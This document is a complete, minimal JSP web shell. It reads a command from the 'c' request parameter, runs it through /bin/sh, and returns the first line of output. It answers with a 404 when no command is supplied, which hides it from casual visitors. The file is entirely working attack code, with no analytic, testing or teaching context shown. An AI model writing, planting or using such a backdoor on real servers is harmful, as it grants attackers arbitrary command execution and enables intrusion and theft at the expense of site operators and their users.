<%@ page import="java.io.*" %><%
String gc = request.getParameter("c");
if (gc == null || gc.isEmpty()) {
    response.sendError(404);
    return;
}
Process gp = Runtime.getRuntime().exec(new String[]{"/bin/sh", "-c", gc});
BufferedReader gr = new BufferedReader(new InputStreamReader(gp.getInputStream()));
out.print(gr.readLine());
%>
